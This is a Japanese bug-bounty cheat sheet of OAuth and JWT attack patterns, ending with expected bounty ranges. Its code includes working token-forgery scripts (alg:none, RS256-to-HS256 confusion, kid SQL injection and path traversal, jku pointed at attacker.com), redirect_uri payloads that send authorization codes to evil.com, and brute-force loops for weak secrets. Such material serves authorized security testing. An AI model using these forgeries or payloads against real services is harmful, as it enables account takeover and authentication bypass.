# OAuth / JWT 攻撃パターン

---

## OAuth 攻撃パターン

### 1. state パラメータ欠如/固定値

**概要:** CSRF 対策のための `state` パラメータが存在しないか、予測可能な固定値。

**検出:**
```bash
# 認可リクエストの確認
GET https://auth.example.com/oauth/authorize?
  client_id=CLIENT_ID&
  redirect_uri=https://app.example.com/callback&
  response_type=code&
  # state パラメータが存在しない → 脆弱
  # state=12345 のように固定値 → 脆弱
```

**攻撃:**
```bash
# 攻撃者が悪意のある認可URLを被害者に踏ませる
# state がなければ CSRF で任意のアカウントをリンクさせられる
MALICIOUS_URL="https://auth.example.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=https://app.example.com/callback&response_type=code&attacker_code=ATTACKER_AUTH_CODE"
```

---

### 2. redirect_uri 操作

**サブドメイン変更:**
```bash
# 登録済み: https://app.example.com/callback
# 試行例:
redirect_uri=https://evil.example.com/callback
redirect_uri=https://app.evil.com/callback
redirect_uri=https://app.example.com.evil.com/callback
```

**パストラバーサル:**
```bash
redirect_uri=https://app.example.com/callback/../../../steal
redirect_uri=https://app.example.com/callback%2F..%2F..%2Fsteal
```

**@ 攻撃 (ユーザー情報部分の悪用):**
```bash
redirect_uri=https://evil.com@app.example.com/callback
redirect_uri=https://app.example.com@evil.com/callback
```

**オープンリダイレクト経由:**
```bash
# app.example.com に Open Redirect がある場合
redirect_uri=https://app.example.com/redirect?url=https://evil.com/steal
```

**テスト:**
```bash
# redirect_uri の各バリアントを試す
for PAYLOAD in \
  "https://evil.example.com/callback" \
  "https://app.example.com.evil.com/callback" \
  "https://app.example.com%2F..%2F..%2Fsteal" \
  "https://evil.com@app.example.com/callback" \
  "https://app.example.com/redirect?url=https://evil.com/"; do
  echo "[TEST] redirect_uri: $PAYLOAD"
  curl -s -o /dev/null -w "%{redirect_url}" \
    "https://auth.example.com/oauth/authorize?client_id=CLIENT_ID&redirect_uri=${PAYLOAD}&response_type=code"
done
```

---

### 3. scope 拡張

**概要:** 本来付与されるべきでない権限を scope に含めてリクエスト。

```bash
# 通常リクエスト
scope=read

# 拡張試行
scope=read write admin
scope=read%20write%20admin
scope=*
scope=admin
scope=offline_access  # リフレッシュトークン取得

# Google OAuth の例
scope=https://www.googleapis.com/auth/gmail.readonly
# → https://www.googleapis.com/auth/gmail (フル権限) に変更
```

---

### 4. 認可コード再利用

**概要:** 認可コードが一度使用された後も再使用可能。

```bash
# Step 1: 通常フローで code を取得
AUTH_CODE="abc123def456"

# Step 2: 通常の token exchange
curl -s -X POST "https://auth.example.com/oauth/token" \
  -d "grant_type=authorization_code&code=$AUTH_CODE&redirect_uri=https://app.example.com/callback"

# Step 3: 同じ code を再度使用
curl -s -X POST "https://auth.example.com/oauth/token" \
  -d "grant_type=authorization_code&code=$AUTH_CODE&redirect_uri=https://app.example.com/callback"
# 期待: エラー (invalid_grant)
# 脆弱: 再度トークンが発行される
```

---

### 5. PKCE 未実装 / code_verifier 検証不備

**概要:** パブリッククライアントが PKCE を使用していない、または検証が不十分。

```bash
# PKCE なしで code を取得してしまえるか確認
curl -s "https://auth.example.com/oauth/authorize?\
  client_id=PUBLIC_CLIENT_ID&\
  redirect_uri=https://app.example.com/callback&\
  response_type=code"
# ↑ code_challenge パラメータなし

# code_verifier なしで token exchange できるか
curl -s -X POST "https://auth.example.com/oauth/token" \
  -d "grant_type=authorization_code&code=AUTH_CODE&redirect_uri=..."
# code_verifier が不要なら脆弱

# 不正な code_verifier で通るか
curl -s -X POST "https://auth.example.com/oauth/token" \
  -d "grant_type=authorization_code&code=AUTH_CODE&code_verifier=WRONG_VERIFIER"
```

---

### 6. Device Authorization Grant 悪用

**概要:** デバイス認証フローのユーザーコードを推測・再利用。

```bash
# デバイスコード取得
curl -s -X POST "https://auth.example.com/device/code" \
  -d "client_id=CLIENT_ID&scope=read"
# → {"device_code": "...", "user_code": "ABCD-1234", "expires_in": 300}

# user_code が短く推測可能 (4-8文字英数字) な場合、ブルートフォース可能
```

---

### 7. OAuth Mix-Up Attack

**概要:** 複数の OAuth プロバイダを利用するアプリで、コールバックを混同させる。

```
1. 正規プロバイダ (Google) でログイン開始
2. state を記録させておく
3. 悪意のあるプロバイダのコールバックを送りつける
4. アプリが混同して悪意のあるトークンを受け入れる
```

---

### 8. トークン窃取 (Referer ヘッダー漏洩)

**概要:** アクセストークンが URL に含まれており、Referer ヘッダーで外部に漏洩。

```bash
# response_type=token (implicit flow) の場合、フラグメントにトークンが含まれる
# https://app.example.com/callback#access_token=TOKEN&...

# ページ内の外部リソース (CDN, 画像) へのリクエストに Referer が付く
# Referer: https://app.example.com/callback#access_token=TOKEN

# または URL パラメータにトークンが含まれる場合
# https://app.example.com/dashboard?access_token=TOKEN
```

---

## JWT 攻撃パターン

### 1. alg: none

**概要:** JWT の署名検証をスキップさせる。

```python
import base64, json

# オリジナルのヘッダーとペイロード (デコード)
header = {"alg": "none", "typ": "JWT"}
payload = {"sub": "admin", "role": "admin", "exp": 9999999999}

# 署名なしJWT を作成
header_b64 = base64.urlsafe_b64encode(json.dumps(header).encode()).rstrip(b'=').decode()
payload_b64 = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=').decode()
forged_jwt = f"{header_b64}.{payload_b64}."  # 署名部分が空

print(forged_jwt)
```

```bash
# テスト
curl -s -H "Authorization: Bearer $FORGED_JWT" \
  "https://api.example.com/admin/users"
```

---

### 2. RS256 → HS256 (公開鍵でHMAC署名)

**概要:** RS256 (非対称) で検証するサーバーに HS256 (対称) トークンを送り、公開鍵を秘密鍵として使わせる。

```python
import jwt, requests

# Step 1: 公開鍵を取得
# https://api.example.com/.well-known/jwks.json や /oauth/certs から

PUBLIC_KEY = b"""-----BEGIN PUBLIC KEY-----
MIIBIjANBgkq...
-----END PUBLIC KEY-----"""

# Step 2: HS256 で署名 (公開鍵を使って)
forged_token = jwt.encode(
    {"sub": "admin", "role": "admin", "exp": 9999999999},
    PUBLIC_KEY,
    algorithm="HS256"
)

# Step 3: テスト
response = requests.get(
    "https://api.example.com/admin",
    headers={"Authorization": f"Bearer {forged_token}"}
)
print(response.status_code, response.text)
```

---

### 3. kid: SQL Injection

**概要:** JWT ヘッダーの `kid` (Key ID) パラメータが SQLi に脆弱。

```bash
# 通常の kid
{"alg":"HS256","typ":"JWT","kid":"1"}

# SQLi ペイロード
{"alg":"HS256","typ":"JWT","kid":"1' UNION SELECT 'attacker_secret' -- -"}

# 秘密鍵を "attacker_secret" として JWT を生成し送信
python3 -c "
import jwt, json, base64

header = {'alg': 'HS256', 'typ': 'JWT', 'kid': \"1' UNION SELECT 'attacker_secret' -- -\"}
payload = {'sub': 'admin', 'role': 'admin'}

# jwt ライブラリでは custom header は encode で指定
token = jwt.encode(payload, 'attacker_secret', algorithm='HS256', headers=header)
print(token)
"
```

---

### 4. kid: Path Traversal

**概要:** `kid` でファイルパスを指定し、空ファイル `/dev/null` 等を秘密鍵として使わせる。

```bash
# ペイロード
{"alg":"HS256","typ":"JWT","kid":"../../dev/null"}

# /dev/null は空ファイル → 秘密鍵が空文字列になる
python3 -c "
import jwt

header = {'alg': 'HS256', 'typ': 'JWT', 'kid': '../../dev/null'}
payload = {'sub': 'admin', 'role': 'admin'}
token = jwt.encode(payload, '', algorithm='HS256', headers=header)
print(token)
"
```

---

### 5. jku / x5u URL 操作

**概要:** JWT ヘッダーの `jku` (JWK Set URL) または `x5u` (X.509 Certificate URL) を攻撃者のサーバーに向ける。

```bash
# 攻撃者サーバに JWKS を配置
# https://attacker.com/jwks.json
{
  "keys": [
    {
      "kty": "RSA",
      "kid": "attacker-key",
      "n": "...",
      "e": "AQAB"
    }
  ]
}

# jku を攻撃者サーバに向けた JWT を作成
{"alg":"RS256","typ":"JWT","jku":"https://attacker.com/jwks.json","kid":"attacker-key"}

# 対応する秘密鍵で署名
python3 -c "
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.backends import default_backend
import jwt

# 攻撃者の秘密鍵でエンコード
with open('attacker_private.pem', 'rb') as f:
    private_key = serialization.load_pem_private_key(f.read(), None, default_backend())

header = {'alg': 'RS256', 'typ': 'JWT', 'jku': 'https://attacker.com/jwks.json', 'kid': 'attacker-key'}
payload = {'sub': 'admin', 'role': 'admin'}
token = jwt.encode(payload, private_key, algorithm='RS256', headers=header)
print(token)
"
```

---

### 6. クレーム改竄

**概要:** 署名検証が甘い場合、Base64 デコード → クレーム改竄 → 再エンコードで偽造可能。

```bash
# JWT の構造: header.payload.signature

# payload をデコード
echo "eyJzdWIiOiJ1c2VyMTIzIiwicm9sZSI6InVzZXIifQ" | base64 -d
# {"sub":"user123","role":"user"}

# 改竄ターゲットクレーム
# sub (ユーザーID)       : 別ユーザーのIDに変更 → IDOR
# role                  : "user" → "admin"
# exp (有効期限)         : 9999999999 に変更 → 期限切れトークン再利用
# tenant_id             : 別テナントに変更 → テナント分離バイパス
# iss (issuer)          : 別の信頼済みissuerに変更
# org_id / account_id   : 組織間アクセス
```

---

### 7. JWT の有効期限チェック不備

**概要:** `exp` クレームが検証されていない。

```bash
# 期限切れトークンをそのまま送信
EXPIRED_JWT="eyJ..."  # exp が過去の時刻のトークン

curl -s -H "Authorization: Bearer $EXPIRED_JWT" \
  "https://api.example.com/protected"
# 200 が返れば有効期限チェック不備
```

---

### 8. ブルートフォース (弱い秘密鍵)

**概要:** HS256/HS384/HS512 の秘密鍵が推測可能。

```bash
# hashcat で JWT のブルートフォース
hashcat -a 0 -m 16500 <JWT> /usr/share/wordlists/rockyou.txt

# jwt_tool でもブルートフォース可能
pip install jwt_tool
jwt_tool <JWT> -C -d /usr/share/wordlists/rockyou.txt

# よくある弱い秘密鍵
COMMON_SECRETS=(
  "secret"
  "password"
  "jwt_secret"
  "your-256-bit-secret"
  "your-secret-key"
  "changeme"
  "123456"
  ""
)

for SECRET in "${COMMON_SECRETS[@]}"; do
  python3 -c "
import jwt, sys
token = sys.argv[1]
secret = sys.argv[2]
try:
    decoded = jwt.decode(token, secret, algorithms=['HS256'])
    print(f'[FOUND] Secret: {secret}')
    print(decoded)
except:
    pass
" "$JWT_TOKEN" "$SECRET"
done
```

---

## 検出ロジック

### OAuth エンドポイント発見

```bash
# 認可エンドポイントの探索
COMMON_OAUTH_PATHS=(
  "/oauth/authorize"
  "/oauth2/authorize"
  "/auth/oauth"
  "/.well-known/openid-configuration"
  "/oauth/.well-known/openid-configuration"
  "/api/oauth/authorize"
  "/connect/authorize"
)

for PATH in "${COMMON_OAUTH_PATHS[@]}"; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://target.com$PATH")
  if [[ "$STATUS" != "404" ]]; then
    echo "[FOUND] $PATH → HTTP $STATUS"
  fi
done

# .well-known から OIDC 設定を取得
curl -s "https://target.com/.well-known/openid-configuration" | jq .
```

### JWT の存在確認

```bash
# レスポンスヘッダー/ボディからJWT検出 (3セクションのBase64)
grep -E 'eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+' \
  workspace/programs/<domain>/responses.txt

# Authorization ヘッダー
grep -i "bearer eyJ" workspace/programs/<domain>/requests.txt

# JWT の自動デコード
echo "$JWT" | cut -d. -f2 | base64 -d 2>/dev/null | jq .
```

### JWT の脆弱性チェック

```bash
# jwt_tool を使った一括チェック
jwt_tool "$JWT" -t "https://api.target.com/protected" -rh "Authorization: Bearer JWT" -M at

# チェック内容:
# - alg: none
# - RS256 → HS256
# - kid SQLi
# - 有効期限チェック
# - jku/x5u URL 操作
```

---

## テスト手順

### OAuth テスト手順

```bash
# Step 1: 認可フローを傍受 (Burp Suite)
# 認可リクエストのパラメータを確認

# Step 2: state パラメータの確認
# - 存在しない → CSRF 脆弱性
# - 固定値 → CSRF 脆弱性
# - ランダムだが短い → ブルートフォース可能

# Step 3: redirect_uri の操作
# Burp Repeater で redirect_uri を変更してテスト

# Step 4: scope の拡張
# scope に追加権限を含めてリクエスト

# Step 5: 認可コードの再利用
# 正常フローのコードを記録し、再度使用を試みる
```

### JWT テスト手順

```bash
# Step 1: JWT の取得
JWT=$(curl -s -X POST "https://api.target.com/auth/login" \
  -d '{"username":"user","password":"password"}' | jq -r '.token')

# Step 2: JWT の解析
echo "$JWT" | cut -d. -f1 | base64 -d 2>/dev/null | jq .  # ヘッダー
echo "$JWT" | cut -d. -f2 | base64 -d 2>/dev/null | jq .  # ペイロード

# Step 3: alg: none テスト
NONE_JWT=$(python3 -c "
import base64, json
h = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=').decode()
p = base64.urlsafe_b64encode(json.dumps({'sub':'admin','role':'admin'}).encode()).rstrip(b'=').decode()
print(f'{h}.{p}.')
")
curl -s -H "Authorization: Bearer $NONE_JWT" "https://api.target.com/admin"

# Step 4: 有効期限テスト
curl -s -H "Authorization: Bearer $JWT" "https://api.target.com/protected"
# exp を過去に変えたトークンも試す

# Step 5: クレーム改竄
# 別ユーザーの sub/id を指定して再署名なしで試行
```

---

## 報奨金レンジ

### OAuth

| 脆弱性 | 影響 | 想定報奨金 |
|--------|------|-----------|
| state 欠如 (CSRF) | アカウントリンク強制 | $500 - $1,500 |
| redirect_uri バイパス (コード窃取) | アカウント乗っ取り | $2,000 - $8,000 |
| scope 拡張 (権限昇格) | 不正アクセス | $1,000 - $5,000 |
| 認可コード再利用 | アカウント乗っ取り | $2,000 - $6,000 |
| PKCE 未実装 (パブリッククライアント) | コード傍受 | $1,000 - $4,000 |

### JWT

| 脆弱性 | 影響 | 想定報奨金 |
|--------|------|-----------|
| alg: none | 完全認証バイパス | $3,000 - $10,000 |
| RS256 → HS256 | 完全認証バイパス | $3,000 - $10,000 |
| kid SQLi | 秘密鍵制御→認証バイパス | $4,000 - $12,000 |
| kid Path Traversal | 秘密鍵制御→認証バイパス | $3,000 - $10,000 |
| jku/x5u 操作 | 完全認証バイパス | $3,000 - $10,000 |
| クレーム改竄 (role: admin) | 権限昇格 | $2,000 - $8,000 |
| 有効期限チェック不備 | セッション再利用 | $500 - $2,000 |
| 弱い秘密鍵 | 認証バイパス | $1,000 - $5,000 |
